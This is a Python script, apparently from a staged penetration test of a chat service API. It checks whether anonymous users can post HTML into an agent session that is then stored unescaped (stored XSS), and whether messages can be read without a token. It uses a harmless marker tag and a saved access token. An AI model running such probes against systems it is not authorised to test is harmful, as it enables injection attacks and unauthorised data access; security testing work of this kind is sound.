# -*- coding: utf-8 -*-
"""Phase6 step2: verify stored-XSS write primitive on our own agent session.
1) anonymous POST /api/chat/send into a brand-new session owned by @xk5520
2) with low-priv token GET /api/chat/sessions?agentAccount=@xk5520 -> check lastMessage raw
3) anonymous GET /api/chat/messages -> check whether messages readable without token
"""
import json, sys, time, os
sys.path.insert(0, "../phase4")
import bbr_client as c

TOKEN = open("token_xk5520_p6.txt", encoding="utf-8").read().strip()
SID = "pz2026_wbtestx1_@xk5520"
AGENT = "@xk5520"
CUST = "pz2026_wbtestx1"
MARK = "<b>wbtest</b>_%s" % int(time.time())

out = {"ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "mark": MARK, "steps": []}

# 1) anonymous send
r = c.send("POST", "/api/chat/send", json_body={
    "sessionId": SID, "agentAccount": AGENT, "speakerType": 1,
    "content": MARK, "customerName": CUST,
})
step = {"n": 1, "req": "anon POST /api/chat/send", "status": r.get("status"), "ms": r.get("ms"),
        "body": c.jbody(r)}
out["steps"].append(step)
print(json.dumps(step, ensure_ascii=False)[:700])
time.sleep(1.5)

# 2) sessions list with token
r = c.send("GET", "/api/chat/sessions?agentAccount=" + AGENT, token=TOKEN)
j = c.jbody(r, limit=400000)
lst = None
if isinstance(j, dict):
    d = j.get("data")
    lst = d if isinstance(d, list) else None
hit = None
if lst:
    for s in lst:
        if isinstance(s, dict) and s.get("sessionKey") == SID:
            hit = s
            break
step = {"n": 2, "req": "auth GET /api/chat/sessions", "status": r.get("status"), "count": len(lst or []),
        "found": bool(hit),
        "hit": {k: hit.get(k) for k in ("id", "sessionKey", "agentAccount", "customerName", "lastMessage", "lastMessageTime")} if hit else None}
out["steps"].append(step)
print(json.dumps(step, ensure_ascii=False)[:700])
json.dump(out, open("xss_check.json", "w", encoding="utf-8"), ensure_ascii=False, indent=1)
time.sleep(1.5)

# 3) anonymous messages read
r = c.send("GET", "/api/chat/messages?sessionId=%s&viewerType=customer" % SID)
j = c.jbody(r)
print(json.dumps({"n": 3, "req": "anon GET /api/chat/messages", "status": r.get("status"),
                  "body": str(j)[:400]}, ensure_ascii=False))
out["steps"].append({"n": 3, "req": "anon GET /api/chat/messages", "status": r.get("status"), "body": c.trim_json(j, 1200)})
json.dump(out, open("xss_check.json", "w", encoding="utf-8"), ensure_ascii=False, indent=1)
